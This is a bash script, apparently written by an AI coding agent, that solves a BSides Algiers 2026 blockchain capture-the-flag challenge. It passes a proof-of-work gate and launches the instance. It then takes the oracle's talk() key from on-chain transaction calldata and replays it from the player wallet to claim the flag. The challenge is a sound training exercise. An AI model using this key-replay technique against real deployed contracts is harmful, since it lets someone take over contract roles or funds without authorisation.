#!/bin/bash
# Solve "The BSides Secret" (BSides Algiers 2026 blockchain oracle challenge)
# Prerequisites: curl, python3, foundry's cast, redpwnpow binary
set -e
BASE="https://blockchain-bsides-secret.challenges.bsides.shellmates.club"
ORIGIN="https://blockchain-bsides-secret.challenges.bsides.shellmates.club"
JAR=/tmp/opencode/bsides-jar.txt
REDPWN=/tmp/opencode/redpwnpow
rm -f "$JAR"

# --- 1. PoW gate -------------------------------------------------------------
CH=$(curl -sS -c "$JAR" "$BASE/challenge")
CHAL=$(echo "$CH" | python3 -c 'import json,sys;print(json.load(sys.stdin)["challenge"])')
SOL=$( "$REDPWN" "$CHAL")
curl -sS -b "$JAR" -c "$JAR" -X POST -H "Content-Type: application/json" \
  -d "{\"solution\":\"$SOL\"}" "$BASE/solution" > /dev/null
echo "[pow] PoW solved"

# --- 2. Launch instance ------------------------------------------------------
curl -sS -b "$JAR" -c "$JAR" -X POST "$BASE/launch" > /dev/null
DATA=""
for i in $(seq 1 20); do
  DATA=$(curl -sS -b "$JAR" -c "$JAR" "$BASE/data")
  echo "$DATA" | grep -q '"0"' && break
  sleep 1
done
echo "$DATA" | grep -q '"0"' || { echo "instance did not start"; exit 1; }
RPC=$(echo "$DATA" | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d["0"]["RPC_URL"].replace("{ORIGIN}","'"$ORIGIN"'"))')
PRIVKEY=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["1"]["PRIVKEY"])')
WALLET=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["3"]["WALLET_ADDR"])')
SETUP=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["2"]["SETUP_CONTRACT_ADDR"])')
TGT=$(cast call "$SETUP" "TARGET()(address)" --rpc-url "$RPC")
echo "[launch] TARGET=$TGT"

# --- 3. Find the oracle's talk() key from chain txs --------------------------
python3 - "$RPC" "$TGT" <<'PY'
import json, sys, urllib.request
rpc, tgt = sys.argv[1], sys.argv[2]
def rpc_call(method, params):
    req = urllib.request.Request(rpc, data=json.dumps(
        {"jsonrpc":"2.0","id":1,"method":method,"params":params}).encode(),
        headers={"Content-Type":"application/json"})
    return json.load(urllib.request.urlopen(req))["result"]
blk = rpc_call("eth_getBlockByNumber", ["latest", True])
key = None
for tx in blk["transactions"]:
    inp = tx.get("input", "")
    if tx.get("to", "").lower() == tgt.lower() and inp.startswith("0x52eab0fa"):
        # talk(bytes32) selector + 32-byte key argument; the key fits in the low bytes
        key = int(inp[-4:], 16)
        break
assert key is not None, "oracle talk() tx not found"
print(f"[oracle] talk key = 0x{key:x}")
open("/tmp/opencode/oracle_key.txt","w").write("%x" % key)
PY
KEY=$(cat /tmp/opencode/oracle_key.txt)

# --- 4. Replay the key from the player wallet -------------------------------
CAL="0x52eab0fa$(python3 -c "print((0x$KEY).to_bytes(32,'big').hex())")"
cast send "$TGT" --data "$CAL" --private-key "$PRIVKEY" --rpc-url "$RPC" > /tmp/opencode/send.txt || true
sleep 1
echo -n "[solver] "
cast call "$TGT" "solver()(address)" --rpc-url "$RPC"
echo -n "[isSolved] "
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC"
echo "expected solver: $WALLET"

# --- 5. Flag ----------------------------------------------------------------
echo -n "[flag] "
curl -sS -b "$JAR" -c "$JAR" "$BASE/flag"
echo
